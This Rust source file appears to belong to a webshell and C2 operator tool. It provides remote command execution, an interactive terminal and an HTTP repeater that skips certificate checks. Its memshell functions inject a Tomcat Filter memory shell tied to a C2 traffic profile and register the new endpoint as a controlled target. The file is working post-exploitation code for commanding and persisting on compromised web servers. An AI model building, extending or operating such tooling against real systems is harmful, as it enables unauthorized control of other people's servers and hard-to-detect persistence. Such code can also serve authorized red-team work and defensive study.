//! Target shell operations (`cmd`, `info`, `netstat`, `invoke_module`), interactive terminal, and HTTP Repeater.

use std::collections::VecDeque;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use dashmap::DashMap;
use serde_json::{json, Value};

use ws_core::encoding::{b64_decode, decode_text};
use ws_core::model::TextEncoding;
use ws_shell::{Operation, OperationResult, ShellSession};

use crate::backend::auth::{require_auth, require_write};
use crate::backend::bridge::{now_ms, BackendCore};
use crate::backend::types::{
    BackendError, BackendEvent, BackendResult, BasicInfo, CmdExecResult, PublicShellProfile,
    RepeaterHistoryEntry, RepeaterRequest, RepeaterResponse, TerminalPollResult,
    TerminalSessionInfo,
};

const INTERACTIVE_SHELL_MODULE: &str = "interactive_shell";
const MAX_TERMINAL_HISTORY: usize = 200;
const MAX_REPEATER_HISTORY: usize = 100;

#[derive(Debug, Clone)]
struct TerminalEntry {
    terminal_id: String,
    shell_id: String,
    remote_session_id: String,
    cwd: String,
    prompt: String,
    encoding: TextEncoding,
    cols: u16,
    rows: u16,
    cursor: i64,
    running: bool,
    closed: bool,
    history: Vec<String>,
}

pub(crate) struct TerminalManager {
    sessions: DashMap<String, Arc<Mutex<TerminalEntry>>>,
}

impl TerminalManager {
    pub(crate) fn new() -> Self {
        Self {
            sessions: DashMap::new(),
        }
    }
}

pub(crate) struct RepeaterManager {
    seq: AtomicU64,
    history: Mutex<VecDeque<RepeaterHistoryEntry>>,
}

impl RepeaterManager {
    pub(crate) fn new() -> Self {
        Self {
            seq: AtomicU64::new(1),
            history: Mutex::new(VecDeque::new()),
        }
    }

    fn push(&self, entry: RepeaterHistoryEntry) {
        if let Ok(mut q) = self.history.lock() {
            if q.len() >= MAX_REPEATER_HISTORY {
                q.pop_back();
            }
            q.push_front(entry);
        }
    }
}

// ---------------------------------------------------------------------------
// Direct shell operations
// ---------------------------------------------------------------------------

async fn run_cmd_with_encoding(
    session: &ShellSession,
    command: &str,
) -> BackendResult<CmdExecResult> {
    match session
        .execute(Operation::Cmd {
            command: command.to_string(),
        })
        .await?
    {
        OperationResult::Cmd { exit_code, stdout } => Ok(CmdExecResult { exit_code, stdout }),
        other => Ok(CmdExecResult {
            exit_code: 0,
            stdout: format!("{other:?}"),
        }),
    }
}

pub(crate) async fn exec_cmd(
    core: &BackendCore,
    id: &str,
    command: &str,
) -> BackendResult<CmdExecResult> {
    let actor = require_write(core)?;
    if command.trim().is_empty() {
        return Err(BackendError::Validation("command cannot be empty".into()));
    }
    let session = core.session(id)?;
    match run_cmd_with_encoding(&session, command).await {
        Ok(res) => {
            core.audit(&actor.username, Some(id), "shell.exec", None, "ok", None);
            core.emit(BackendEvent::ShellsChanged {
                shell_id: Some(id.to_string()),
                action: "exec".to_string(),
            });
            Ok(res)
        }
        Err(e) => {
            let msg = e.to_string();
            core.audit(
                &actor.username,
                Some(id),
                "shell.exec",
                None,
                "error",
                Some(&msg),
            );
            Err(e)
        }
    }
}

pub(crate) async fn shell_info(core: &BackendCore, id: &str) -> BackendResult<BasicInfo> {
    let _ = require_auth(core)?;
    let session = core.session(id)?;
    let info = session.ensure().await?;
    Ok(info)
}

pub(crate) async fn shell_netstat(core: &BackendCore, id: &str) -> BackendResult<String> {
    let _ = require_auth(core)?;
    let session = core.session(id)?;
    match session.execute(Operation::Netstat).await? {
        OperationResult::Text { text } => Ok(text),
        other => Ok(format!("{other:?}")),
    }
}

pub(crate) fn operation_result_to_value(res: OperationResult) -> Value {
    match res {
        OperationResult::Basic(info) => json!(info),
        OperationResult::Cmd { exit_code, stdout } => {
            json!({ "exit_code": exit_code, "stdout": stdout })
        }
        OperationResult::Files(entries) => json!({ "entries": entries }),
        OperationResult::FileData { data_b64 } => json!({ "data_b64": data_b64 }),
        OperationResult::Text { text } => json!({ "text": text }),
        OperationResult::Json { json: raw } => {
            serde_json::from_str(&raw).unwrap_or_else(|_| json!({ "raw": raw }))
        }
        OperationResult::Ok => json!({ "ok": true }),
    }
}

pub(crate) async fn invoke_module(
    core: &BackendCore,
    id: &str,
    module: &str,
    params: Value,
) -> BackendResult<Value> {
    let actor = require_write(core)?;
    let mod_name = module.trim();
    if mod_name.is_empty() {
        return Err(BackendError::Validation(
            "module name cannot be empty".into(),
        ));
    }
    let session = core.session(id)?;
    let params_json = serde_json::to_string(&params)
        .map_err(|e| BackendError::Validation(format!("invalid params JSON: {e}")))?;
    match session
        .execute(Operation::ModuleInvoke {
            module: mod_name.to_string(),
            params_json,
        })
        .await
    {
        Ok(res) => {
            core.audit(
                &actor.username,
                Some(id),
                "shell.module",
                None,
                "ok",
                Some(mod_name),
            );
            Ok(operation_result_to_value(res))
        }
        Err(e) => {
            let msg = e.to_string();
            core.audit(
                &actor.username,
                Some(id),
                "shell.module",
                None,
                "error",
                Some(&msg),
            );
            Err(BackendError::from(e))
        }
    }
}

fn url_origin(url: &str) -> Option<String> {
    let t = url.trim();
    let scheme_end = t.find("://")? + 3;
    let rest = &t[scheme_end..];
    let end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    Some(format!("{}://{}", &t[..scheme_end - 3], &rest[..end]))
}

/// Create a new saved target that connects to an injected profile memory shell:
/// reuses the source target's connection password / secret key / runtime and keeps
/// the injected C2 profile, only swapping the URL to `<origin><url_pattern>`.
pub(crate) fn memshell_create_target(
    core: &BackendCore,
    source_id: &str,
    url_pattern: &str,
    filter_name: &str,
    c2_profile: &str,
) -> BackendResult<PublicShellProfile> {
    let _ = require_write(core)?;
    let (source, _) = core.shell_profile_and_c2(source_id)?;
    let origin = url_origin(&source.url).ok_or_else(|| {
        BackendError::Validation(format!("无法从源目标 URL 解析 origin: {}", source.url))
    })?;
    let mut route = url_pattern.trim().to_string();
    if route.is_empty() {
        return Err(BackendError::Validation("路由路径不能为空".into()));
    }
    if !route.starts_with('/') {
        route.insert(0, '/');
    }
    let mut profile = source;
    profile.id.clear();
    profile.url = format!("{origin}{route}");
    if !c2_profile.trim().is_empty() {
        profile.c2_profile = c2_profile.trim().to_string();
    }
    let filter = if filter_name.trim().is_empty() {
        "wsnext_ms"
    } else {
        filter_name.trim()
    };
    profile.remark = format!("memshell {route} ({filter})");
    profile.note.clear();
    crate::backend::shells::save_shell(core, profile)
}

/// Inject a Tomcat Filter memory shell bound to the selected C2 traffic profile
/// (or the shell's bound profile when `c2_profile` is empty). Request carrier, encryption
/// chains and envelope follow the chosen profile; auth keys come from the opened shell.
pub(crate) async fn memshell_inject_profile(
    core: &BackendCore,
    id: &str,
    url_pattern: &str,
    filter_name: &str,
    c2_profile: &str,
) -> BackendResult<Value> {
    let actor = require_write(core)?;
    let (profile, bound_c2) = core.shell_profile_and_c2(id)?;
    let c2 = if c2_profile.trim().is_empty() {
        bound_c2.ok_or_else(|| {
            BackendError::Validation(
                "当前目标未绑定流量模板(c2_profile)，请选择其他流量模板，或改用内置 JSON 内存马"
                    .into(),
            )
        })?
    } else {
        core.c2_profile_by_name(c2_profile.trim())?
    };
    let spec =
        ws_generator::profile_memshell_spec(&c2, &profile.auth.secret_key, &profile.auth.password)
            .map_err(|e| BackendError::Validation(e.to_string()))?;
    let session = core.session(id)?;
    let args = json!({
        "urlPattern": url_pattern,
        "filterName": filter_name,
        "spec": spec,
    });
    let params_json = json!({ "method": "injectProfile", "args": args }).to_string();
    match session
        .execute(Operation::ModuleInvoke {
            module: "memshell".to_string(),
            params_json,
        })
        .await
    {
        Ok(res) => {
            core.audit(
                &actor.username,
                Some(id),
                "shell.module",
                None,
                "ok",
                Some("memshell.injectProfile"),
            );
            Ok(operation_result_to_value(res))
        }
        Err(e) => {
            let msg = e.to_string();
            core.audit(
                &actor.username,
                Some(id),
                "shell.module",
                None,
                "error",
                Some(&msg),
            );
            Err(e.into())
        }
    }
}

// ---------------------------------------------------------------------------
// Interactive terminal sessions (`interactive_shell` runtime module)
// ---------------------------------------------------------------------------

async fn invoke_shell_module(
    session: &ShellSession,
    method: &str,
    args: Value,
) -> BackendResult<Value> {
    let params_json = json!({ "method": method, "args": args }).to_string();
    let res = session
        .execute(Operation::ModuleInvoke {
            module: INTERACTIVE_SHELL_MODULE.to_string(),
            params_json,
        })
        .await?;
    match res {
        OperationResult::Json { json } => serde_json::from_str(&json).map_err(|e| {
            BackendError::Network(format!("invalid interactive_shell JSON response: {e}"))
        }),
        other => Err(BackendError::Network(format!(
            "unexpected interactive_shell result: {other:?}"
        ))),
    }
}

fn extract_error_msg(val: &Value) -> &str {
    val.get("error")
        .and_then(|e| {
            e.get("message")
                .and_then(Value::as_str)
                .or_else(|| e.as_str())
        })
        .or_else(|| val.get("message").and_then(Value::as_str))
        .unwrap_or("interactive_shell module returned failure")
}

fn ensure_module_success(val: &Value) -> BackendResult<()> {
    if val.get("success").and_then(Value::as_bool) == Some(false) {
        return Err(BackendError::Network(extract_error_msg(val).to_string()));
    }
    Ok(())
}

pub(crate) fn decode_b64_text(b64: &str, encoding: TextEncoding) -> BackendResult<String> {
    if b64.is_empty() {
        return Ok(String::new());
    }
    let bytes = b64_decode(b64)?;
    Ok(decode_text(&bytes, encoding))
}

fn is_busy_response(val: &Value) -> bool {
    if val.get("busy").and_then(Value::as_bool) == Some(true) {
        return true;
    }
    if val
        .get("status")
        .and_then(Value::as_str)
        .is_some_and(|s| s.eq_ignore_ascii_case("busy"))
    {
        return true;
    }
    let code = val.get("code").and_then(Value::as_str).or_else(|| {
        val.get("error")
            .and_then(|e| e.get("code"))
            .and_then(Value::as_str)
    });
    if let Some(c) = code {
        let u = c.to_ascii_uppercase();
        if u == "BUSY" || u == "SESSION_BUSY" {
            return true;
        }
    }
    if val.get("success").and_then(Value::as_bool) == Some(false) {
        return extract_error_msg(val).to_ascii_lowercase().contains("busy");
    }
    false
}

pub(crate) async fn terminal_create(
    core: &BackendCore,
    shell_id: &str,
    program: Option<String>,
    workdir: Option<String>,
    cols: u16,
    rows: u16,
) -> BackendResult<TerminalSessionInfo> {
    let actor = require_write(core)?;
    let session = core.session(shell_id)?;
    let mut args = serde_json::Map::new();
    if let Some(p) = program.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
        args.insert("program".to_string(), Value::String(p.to_string()));
    }
    if let Some(w) = workdir.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
        args.insert("workdir".to_string(), Value::String(w.to_string()));
    }

    let encoding = session.client.profile.encoding;
    let raw = match invoke_shell_module(&session, "start", Value::Object(args)).await {
        Ok(v) => match ensure_module_success(&v) {
            Ok(()) => v,
            Err(e) => {
                core.audit(
                    &actor.username,
                    Some(shell_id),
                    "terminal.create",
                    None,
                    "error",
                    Some(&e.to_string()),
                );
                return Err(e);
            }
        },
        Err(e) => {
            core.audit(
                &actor.username,
                Some(shell_id),
                "terminal.create",
                None,
                "error",
                Some(&e.to_string()),
            );
            return Err(e);
        }
    };
    let remote_session_id = raw
        .get("sessionId")
        .and_then(Value::as_str)
        .filter(|s| !s.is_empty())
        .ok_or_else(|| BackendError::Network("interactive_shell start missing sessionId".into()))?
        .to_string();
    let cwd = raw
        .get("cwd")
        .and_then(Value::as_str)
        .unwrap_or("")
        .to_string();
    let prompt = raw
        .get("prompt")
        .and_then(Value::as_str)
        .unwrap_or("")
        .to_string();
    let initial_output = decode_b64_text(
        raw.get("outputBase64")
            .and_then(Value::as_str)
            .unwrap_or(""),
        encoding,
    )?;
    let cursor = raw.get("cursor").and_then(Value::as_i64).unwrap_or(0);
    let running = raw.get("running").and_then(Value::as_bool).unwrap_or(false);

    let terminal_id = uuid::Uuid::new_v4().to_string();
    let cols = if cols == 0 { 80 } else { cols };
    let rows = if rows == 0 { 24 } else { rows };
    let entry = TerminalEntry {
        terminal_id: terminal_id.clone(),
        shell_id: shell_id.to_string(),
        remote_session_id,
        cwd: cwd.clone(),
        prompt: prompt.clone(),
        encoding,
        cols,
        rows,
        cursor,
        running,
        closed: false,
        history: Vec::new(),
    };
    core.terminals
        .sessions
        .insert(terminal_id.clone(), Arc::new(Mutex::new(entry)));

    core.audit(
        &actor.username,
        Some(shell_id),
        "terminal.create",
        None,
        "ok",
        Some(&terminal_id),
    );
    Ok(TerminalSessionInfo {
        terminal_id,
        shell_id: shell_id.to_string(),
        cwd,
        prompt,
        cols,
        rows,
        running,
        initial_output,
        cursor,
    })
}

fn get_terminal_entry(
    core: &BackendCore,
    terminal_id: &str,
) -> BackendResult<Arc<Mutex<TerminalEntry>>> {
    core.terminals
        .sessions
        .get(terminal_id)
        .map(|r| r.value().clone())
        .ok_or_else(|| BackendError::NotFound(format!("terminal session not found: {terminal_id}")))
}

pub(crate) async fn terminal_input(
    core: &BackendCore,
    terminal_id: &str,
    data: &str,
) -> BackendResult<TerminalPollResult> {
    let _ = require_write(core)?;
    let entry_arc = get_terminal_entry(core, terminal_id)?;
    let (shell_id, remote_id, closed) = {
        let mut g = entry_arc
            .lock()
            .map_err(|_| BackendError::Internal("terminal lock poisoned".into()))?;
        let trimmed = data.trim_end_matches(['\r', '\n']);
        if !trimmed.is_empty() {
            if g.history.len() >= MAX_TERMINAL_HISTORY {
                g.history.remove(0);
            }
            g.history.push(trimmed.to_string());
        }
        (g.shell_id.clone(), g.remote_session_id.clone(), g.closed)
    };
    if closed {
        return Err(BackendError::Validation(
            "terminal session is already closed".into(),
        ));
    }

    let session = core.session(&shell_id)?;
    match invoke_shell_module(
        &session,
        "submitLine",
        json!({ "sessionId": remote_id, "line": data }),
    )
    .await
    {
        Ok(raw) => {
            if !is_busy_response(&raw) {
                ensure_module_success(&raw)?;
                if let Ok(mut g) = entry_arc.lock() {
                    if let Some(r) = raw.get("running").and_then(Value::as_bool) {
                        g.running = r;
                    }
                }
            }
        }
        Err(e) if e.to_string().to_ascii_lowercase().contains("busy") => {}
        Err(e) => return Err(e),
    }

    let mut poll = terminal_poll(core, terminal_id).await?;
    // Allow quick commands (e.g. `echo` on cmd.exe) to flush stdout in the same input round-trip.
    if poll.running && poll.output.is_empty() {
        tokio::time::sleep(Duration::from_millis(120)).await;
        poll = terminal_poll(core, terminal_id).await?;
    }
    Ok(poll)
}

pub(crate) async fn terminal_poll(
    core: &BackendCore,
    terminal_id: &str,
) -> BackendResult<TerminalPollResult> {
    let _ = require_auth(core)?;
    let entry_arc = get_terminal_entry(core, terminal_id)?;
    let (shell_id, remote_id, prev_cursor, closed, encoding) = {
        let g = entry_arc
            .lock()
            .map_err(|_| BackendError::Internal("terminal lock poisoned".into()))?;
        (
            g.shell_id.clone(),
            g.remote_session_id.clone(),
            g.cursor,
            g.closed,
            g.encoding,
        )
    };
    if closed {
        let g = entry_arc
            .lock()
            .map_err(|_| BackendError::Internal("terminal lock poisoned".into()))?;
        return Ok(TerminalPollResult {
            terminal_id: terminal_id.to_string(),
            output: String::new(),
            cursor: g.cursor,
            running: false,
            exit_code: None,
            prompt: g.prompt.clone(),
            closed: true,
        });
    }

    let session = core.session(&shell_id)?;
    let raw = invoke_shell_module(
        &session,
        "poll",
        json!({ "sessionId": remote_id, "cursor": prev_cursor }),
    )
    .await?;
    ensure_module_success(&raw)?;

    let cursor = raw
        .get("cursor")
        .and_then(Value::as_i64)
        .unwrap_or(prev_cursor);
    let output = decode_b64_text(
        raw.get("outputBase64")
            .and_then(Value::as_str)
            .unwrap_or(""),
        encoding,
    )?;
    let running = raw.get("running").and_then(Value::as_bool).unwrap_or(false);
    let exit_code = raw.get("exitCode").and_then(Value::as_i64);
    let prompt = raw
        .get("prompt")
        .and_then(Value::as_str)
        .unwrap_or("")
        .to_string();
    let cwd = raw
        .get("cwd")
        .and_then(Value::as_str)
        .unwrap_or("")
        .to_string();

    {
        let mut g = entry_arc
            .lock()
            .map_err(|_| BackendError::Internal("terminal lock poisoned".into()))?;
        g.cursor = cursor;
        g.running = running;
        if !prompt.is_empty() {
            g.prompt = prompt.clone();
        }
        if !cwd.is_empty() {
            g.cwd = cwd;
        }
    }

    if !output.is_empty() {
        core.emit(BackendEvent::TerminalOutput {
            terminal_id: terminal_id.to_string(),
            shell_id,
            output: output.clone(),
            prompt: prompt.clone(),
            running,
            exit_code,
        });
    }

    Ok(TerminalPollResult {
        terminal_id: terminal_id.to_string(),
        output,
        cursor,
        running,
        exit_code,
        prompt,
        closed: false,
    })
}

pub(crate) async fn terminal_interrupt(core: &BackendCore, terminal_id: &str) -> BackendResult<()> {
    let _ = require_write(core)?;
    let entry_arc = get_terminal_entry(core, terminal_id)?;
    let (shell_id, remote_id) = {
        let g = entry_arc
            .lock()
            .map_err(|_| BackendError::Internal("terminal lock poisoned".into()))?;
        (g.shell_id.clone(), g.remote_session_id.clone())
    };
    let session = core.session(&shell_id)?;
    let raw = invoke_shell_module(&session, "interrupt", json!({ "sessionId": remote_id })).await?;
    ensure_module_success(&raw)
}

pub(crate) fn terminal_resize(
    core: &BackendCore,
    terminal_id: &str,
    cols: u16,
    rows: u16,
) -> BackendResult<()> {
    let _ = require_write(core)?;
    let entry_arc = get_terminal_entry(core, terminal_id)?;
    let mut g = entry_arc
        .lock()
        .map_err(|_| BackendError::Internal("terminal lock poisoned".into()))?;
    g.cols = cols.max(1);
    g.rows = rows.max(1);
    Ok(())
}

pub(crate) async fn terminal_close(core: &BackendCore, terminal_id: &str) -> BackendResult<()> {
    let actor = require_write(core)?;
    let entry_arc = get_terminal_entry(core, terminal_id)?;
    let (shell_id, remote_id) = {
        let mut g = entry_arc
            .lock()
            .map_err(|_| BackendError::Internal("terminal lock poisoned".into()))?;
        g.closed = true;
        g.running = false;
        (g.shell_id.clone(), g.remote_session_id.clone())
    };
    if let Ok(session) = core.session(&shell_id) {
        let _ = invoke_shell_module(&session, "stop", json!({ "sessionId": remote_id })).await;
    }
    core.terminals.sessions.remove(terminal_id);
    core.audit(
        &actor.username,
        Some(&shell_id),
        "terminal.close",
        None,
        "ok",
        Some(terminal_id),
    );
    Ok(())
}

pub(crate) fn terminal_list(
    core: &BackendCore,
    shell_id: Option<&str>,
) -> BackendResult<Vec<TerminalSessionInfo>> {
    let _ = require_auth(core)?;
    let mut out = Vec::new();
    for item in core.terminals.sessions.iter() {
        if let Ok(g) = item.value().lock() {
            if let Some(sid) = shell_id.map(str::trim).filter(|s| !s.is_empty()) {
                if g.shell_id != sid {
                    continue;
                }
            }
            out.push(TerminalSessionInfo {
                terminal_id: g.terminal_id.clone(),
                shell_id: g.shell_id.clone(),
                cwd: g.cwd.clone(),
                prompt: g.prompt.clone(),
                cols: g.cols,
                rows: g.rows,
                running: g.running,
                initial_output: String::new(),
                cursor: g.cursor,
            });
        }
    }
    Ok(out)
}

pub(crate) fn terminal_history(
    core: &BackendCore,
    terminal_id: &str,
) -> BackendResult<Vec<String>> {
    let _ = require_auth(core)?;
    let entry_arc = get_terminal_entry(core, terminal_id)?;
    let g = entry_arc
        .lock()
        .map_err(|_| BackendError::Internal("terminal lock poisoned".into()))?;
    Ok(g.history.clone())
}

// ---------------------------------------------------------------------------
// HTTP Repeater
// ---------------------------------------------------------------------------

pub(crate) async fn repeater_send(
    core: &BackendCore,
    req: RepeaterRequest,
) -> BackendResult<RepeaterResponse> {
    let actor = require_write(core)?;
    let url = req.url.trim().to_string();
    if !url.starts_with("http://") && !url.starts_with("https://") {
        return Err(BackendError::Validation(
            "repeater url must start with http:// or https://".into(),
        ));
    }
    let method_str = req.method.trim().to_ascii_uppercase();
    let method = reqwest::Method::from_bytes(method_str.as_bytes())
        .map_err(|_| BackendError::Validation(format!("invalid HTTP method: {method_str}")))?;

    let mut builder = reqwest::Client::builder()
        .timeout(Duration::from_millis(req.timeout_ms.clamp(500, 120_000)))
        .danger_accept_invalid_certs(true);

    if !req.follow_redirects {
        builder = builder.redirect(reqwest::redirect::Policy::none());
    }

    if req.use_shell_proxy {
        if let Some(sid) = req
            .shell_id
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
        {
            let st = core
                .storage
                .lock()
                .map_err(|_| BackendError::Internal("storage lock poisoned".into()))?;
            if let Some(profile) = st.get_shell(sid, &core.vault)? {
                if profile.proxy.is_enabled() {
                    let scheme = match profile.proxy.kind.trim().to_ascii_lowercase().as_str() {
                        "socks5" => "socks5h",
                        _ => "http",
                    };
                    let proxy_url =
                        format!("{scheme}://{}:{}", profile.proxy.host, profile.proxy.port);
                    let mut proxy = reqwest::Proxy::all(&proxy_url).map_err(|e| {
                        BackendError::Validation(format!("invalid shell proxy: {e}"))
                    })?;
                    if !profile.proxy.username.is_empty() {
                        proxy = proxy.basic_auth(&profile.proxy.username, &profile.proxy.password);
                    }
                    builder = builder.proxy(proxy);
                }
            }
        }
    }

    let client = builder
        .build()
        .map_err(|e| BackendError::Network(format!("failed to build HTTP client: {e}")))?;

    let mut req_builder = client.request(method.clone(), &url);
    for (k, v) in &req.headers {
        let name = k.trim();
        if !name.is_empty() {
            req_builder = req_builder.header(name, v.as_str());
        }
    }
    if method != reqwest::Method::GET && method != reqwest::Method::HEAD && !req.body.is_empty() {
        req_builder = req_builder.body(req.body.clone());
    }

    let started = Instant::now();
    let res = req_builder.send().await;
    let duration_ms = started.elapsed().as_millis() as u64;
    let entry_id = core.repeater.seq.fetch_add(1, Ordering::Relaxed);

    match res {
        Ok(resp) => {
            let status = resp.status();
            let status_code = status.as_u16();
            let status_text = status.canonical_reason().unwrap_or("").to_string();
            let headers: Vec<(String, String)> = resp
                .headers()
                .iter()
                .map(|(k, v)| (k.as_str().to_string(), v.to_str().unwrap_or("").to_string()))
                .collect();
            let raw_bytes = resp
                .bytes()
                .await
                .map_err(|e| BackendError::Network(format!("failed reading HTTP body: {e}")))?;
            let body_size = raw_bytes.len();
            let raw_text = String::from_utf8_lossy(&raw_bytes).into_owned();
            let (body_text, is_json) = match serde_json::from_str::<Value>(&raw_text) {
                Ok(v) if v.is_object() || v.is_array() => {
                    (serde_json::to_string_pretty(&v).unwrap_or(raw_text), true)
                }
                _ => (raw_text, false),
            };
            let preview: String = body_text.chars().take(240).collect();

            core.repeater.push(RepeaterHistoryEntry {
                id: entry_id,
                ts_ms: now_ms(),
                shell_id: req.shell_id.clone(),
                request: req.clone(),
                status: Some(status_code),
                status_text: status_text.clone(),
                duration_ms,
                error: None,
                response_preview: preview,
            });
            core.audit(
                &actor.username,
                req.shell_id.as_deref(),
                "repeater.send",
                None,
                "ok",
                Some(&format!("{method_str} {url} -> {status_code}")),
            );
            Ok(RepeaterResponse {
                status: status_code,
                status_text,
                duration_ms,
                headers,
                body_text,
                body_size,
                is_json,
            })
        }
        Err(e) => {
            let msg = e.to_string();
            core.repeater.push(RepeaterHistoryEntry {
                id: entry_id,
                ts_ms: now_ms(),
                shell_id: req.shell_id.clone(),
                request: req,
                status: None,
                status_text: "ERROR".to_string(),
                duration_ms,
                error: Some(msg.clone()),
                response_preview: String::new(),
            });
            Err(BackendError::Network(msg))
        }
    }
}

pub(crate) fn repeater_history(
    core: &BackendCore,
    shell_id: Option<&str>,
) -> BackendResult<Vec<RepeaterHistoryEntry>> {
    let _ = require_auth(core)?;
    let q = core
        .repeater
        .history
        .lock()
        .map_err(|_| BackendError::Internal("repeater history lock poisoned".into()))?;
    let items = q
        .iter()
        .filter(
            |item| match shell_id.map(str::trim).filter(|s| !s.is_empty()) {
                Some(sid) => item.shell_id.as_deref() == Some(sid),
                None => true,
            },
        )
        .cloned()
        .collect();
    Ok(items)
}

pub(crate) fn repeater_clear_history(
    core: &BackendCore,
    shell_id: Option<&str>,
) -> BackendResult<()> {
    let _ = require_write(core)?;
    let mut q = core
        .repeater
        .history
        .lock()
        .map_err(|_| BackendError::Internal("repeater history lock poisoned".into()))?;
    match shell_id.map(str::trim).filter(|s| !s.is_empty()) {
        Some(sid) => q.retain(|item| item.shell_id.as_deref() != Some(sid)),
        None => q.clear(),
    }
    Ok(())
}
